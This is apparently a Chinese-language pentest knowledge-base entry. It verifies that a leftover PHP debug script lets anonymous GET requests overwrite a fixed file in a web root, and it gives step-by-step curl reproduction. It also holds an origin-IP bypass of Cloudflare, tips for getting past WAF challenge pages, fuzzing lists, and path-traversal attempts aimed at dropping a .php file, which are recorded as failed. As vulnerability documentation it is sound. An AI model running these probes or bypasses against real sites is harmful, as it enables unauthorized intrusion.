# 匿名文件写入原语：调试加密自测脚本 test-encrypt-php.php 固定覆盖写 docroot 根 encrypted_output.txt

来源：task#238 / finding_id=3500（finding_checks.verdict=verified，findings.status=confirmed，severity=low）
实例：`https://<HOST>/main/test-encrypt-php.php`（Apache + PHP；Cloudflare 前置，源站 `<ORIGIN_IP>`）
关联：同目录**读方向**全集见 kb#28776（Apache autoindex + misc-functions.zip + test.php 19837B 源码回显）。
本条补的是**写方向**：kb#28776 只把 test-encrypt 记为「加解密工具匿名可用」，未验证它会把密文真实落盘并覆盖 web 根文件。

## 0. 一句话结论
零凭据 `GET /main/test-encrypt-php.php` 每次都会以硬编码明文做 AES-256-GCM 加密，并把固定 89B 密文写入/覆盖 vhost **docroot 根**下的 `encrypted_output.txt`（mtime 与正文同步变化）。这是成立的「匿名写 web 根文件」原语；但输出文件名、落点路径、待加密明文三者全不可控，无法写入 `.php` 或指定名文件 → 不构成脚本驻留/命令执行。

## 1. 前置条件
- 零账号 / 零 Cookie / 零 Token，只需要能发 GET。
- 目标存在 PHP 调试自测脚本残留（典型：`/main/`、`/test/`、`/dev/` 之类的 dev 目录与生产同根），且 PHP 进程对 docroot 有写权限。
- 通道：优先直连源站（CF 边缘会插挑战页）
  `curl -sk --noproxy '*' --connect-to <HOST>:443:<ORIGIN_IP>:443 ...`
  绕开判据：响应头**无** `cf-ray` / `cf-cache-status`。
- 串行 ≥2s，不要并发。遇到 11~13KB 的 `One moment, please...`（Imunify360）或 `000` 一律重取，**不记阴性**。

## 2. 复现三步：写 → 回读 → 复写证真

### 2.1 触发写入
```bash
curl -sk --noproxy '*' -A "$UA" -D - "https://<HOST>/main/test-encrypt-php.php"
```
期望 `HTTP 200`（实例为 248B），回显三行：
```
Plaintext : Hello from PHP Encryption Test!
Encrypted : v2.<iv_b64>.<ct_b64>.<tag_b64>
Saved to encrypted_output.txt
```

### 2.2 回读落点（关键：在 docroot 根，不在 /main/）
```bash
curl -sk --noproxy '*' -w '/main/: %{http_code} %{size_download}\n' "https://<HOST>/main/encrypted_output.txt"  # 期望 404（Apache 原生 355B）
curl -sk --noproxy '*' -w 'root  : %{http_code} %{size_download}\n' "https://<HOST>/encrypted_output.txt"       # 期望 200 / 89B
```
命中响应头：`Content-Type: text/plain`、`Accept-Ranges: bytes`；正文形如
`v2.dOioa0VC4ombErpC.v/q8LqijFiFqmAVn5pW5u2H7bI9Q5XCdR7Bn7Uaa2g==.ZLNnDSHOxshA7EolWaLedw==`
（格式 `v2.<iv>.<ciphertext>.<tag>`，每轮随 IV 变化）

跨 vhost 校验：用 `Host: <OTHER_VHOST>` 取同名路径 → 404，说明写入绑定当前 vhost 的 docroot。

### 2.3 证明「真写入」而不是静态文件（两发对照，缺一不可）
```bash
curl -sk --noproxy '*' -o /dev/null "https://<HOST>/main/test-encrypt-php.php"; sleep 2
curl -sk --noproxy '*' -I "https://<HOST>/encrypted_output.txt"
```
- 命中：`Last-Modified` 刷新（实例 01:16:46 → 01:16:53 GMT），`Content-Length` 恒 89，正文密文再次改变。
- 对照 A：**只** HEAD 空转 → mtime 不变。
- 对照 B：**只** `GET /main/test-decrypt-php.php` → mtime 也不变。
  ⇒ 重写确由 test-encrypt-php.php 的匿名请求触发。

## 3. 可控性证否矩阵（决定能否升级为 .php 驻留；本矩阵全部为阴性）

| 维度 | 试过的输入 | 结果 |
|---|---|---|
| 输出文件名 | 15 名：`filename fname file name out output output_file outfile path filepath dest target save save_to tmp_name`；补 12 名：`file_name save_as out_path output_path write_path fpath dst savefile outputname output_name pathname writefile` | 回显恒为 `Saved to encrypted_output.txt` |
| 信道 | GET query / POST form 逐名 / JSON 全键并集 / multipart 全键并集 | 四种全同构，无任何新名字出现 |
| 路径穿越 | `filename/file/name/output/outfile/save_to` 值改为 `../<dir>/<marker>.php` | 6 条落挑战页（被墙，非阴性）、其余仍 248B；回读 `/main/<marker>*.php` 全 404，未观测到穿越落盘 |
| 上传 part | multipart 带真实文件 part（`file/upload/image` × `<marker>_up_*.php`） | 全部 404 / PHP-FPM 16B `File not found.`，未落盘；`/main/` autoindex 前后 diff 为空 |
| 明文内容 | 30+ 候选键（`plaintext plain text data input str msg message value content raw string payload body clear cleartext original secret data_to_encrypt str_to_encrypt text_to_encrypt plain_text textarea enc_input` 等）+ raw body（text/plain、无等号 form） | 响应恒 248B，Plaintext 段固定 `Hello from PHP Encryption Test!`，响应体里 grep 不到任何注入标记 |

结论：文件名不可控、路径不可控、内容不可控 ⇒ **写不出 `.php`、也写不出指定名文件**。

## 4. 旁路排查（同一批已证否，避免重复试错）
- 源码泄露旁路：`test-encrypt-php.php` / `test-decrypt-php.php` 的 `.bak/.bak2/.old/.orig/.save/.txt/.php1/.swp/~/.psrc/.inc` 共 22 条 → 全 404（355B Apache 或 16B PHP-FPM），无源码。
- WebDAV 旁路：两 vhost 根 `OPTIONS` → 200 且 `Allow: HEAD,GET,POST,OPTIONS`（**无 DAV 头**）；`PROPFIND/MKCOL/PUT/DELETE` 全 405｜388，PUT 后回读 404｜355 ⇒ mod_dav 未开放，无任意文件写入。
- 解密端点不是预言机：`GET /main/test-decrypt-php.php` → 200 / 294B，固定打印同一密文并解出固定 hex；`payload/ciphertext/data/input/str/ct/cipher` 在 GET/POST 下输出同一 294B，喂 `NOTACIPHER` 也照常打印 ⇒ 不接收外部密文。该 hex 用 pycryptodome 按 hex→32B / ascii[:32] / ascii 全串 / 两种 base64 解释，对本轮 5 条真实 `v2` 密文做 AES-256-GCM `decrypt_and_verify` 全部 tag 校验失败 ⇒ 不能直接当 AES 密钥（但也未证否其它用途，故不按密钥泄露定级）。

## 5. 判据汇总（三条，任一不成立即不能下结论）
1. `GET /main/test-encrypt-php.php` → 200 且回显 `Saved to <固定名>`；
2. 该固定名在 **docroot 根**可 200 读回（`/main/<名>` 是 404）；
3. 连续两次触发后该文件 `Last-Modified` 与正文**同时变化**，且 HEAD 空转 / 只读解密端点两个对照均不变。

## 6. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 000 / 空响应 | 没加 `--noproxy '*'`，或走代理被截断 |
| 11~13KB `One moment, please...` | Imunify360/WAF 挑战页，是**被墙不是阴性**；换出口或补 `wsidchk` 后重取 |
| 403 + 无 cf-ray | 边缘或源站 ACL 拦了；确认 `--connect-to` 是否生效 |
| 200 但 body 是 HTML 首页 | 打错 vhost / 打到 SPA 兜底；确认是目标子域 |
| `/main/<文件>` 404 而根 200 | 正常——落点在 docroot 根，不是脚本所在目录 |
| mtime 不变 | 脚本已被清理为只读版，或写权限被 revoke → 写原语不成立（证伪条件 c） |
| 回显的 `Saved to X` 变成你要的名字 | 证伪「文件名不可控」→ 立刻评估能否写 `.php`（本条应被推翻，需另立条目） |
| 注入标记出现在 Plaintext 段 | 证伪「明文硬编码」→ 可考虑写入可控内容的路径 |

## 7. 影响与边界（如实）
- **成立**：零凭据的任何公网请求方都能反复创建/覆盖 web 根下的一个文件。副作用 = 资源滥用 + 文件完整性扰动 + 暴露内部加密自测脚本与加密格式（`v2.<iv>.<ct>.<tag>`）。
- **不成立**：因文件名/路径/明文均不可控，写不出 `.php`、也指定不了落点 ⇒ **未**取得脚本驻留入口与命令执行。
- **纪律**：写入目标只限脚本自身固定的输出文件，不覆盖既有业务文件、不删除任何内容、不做批量连发。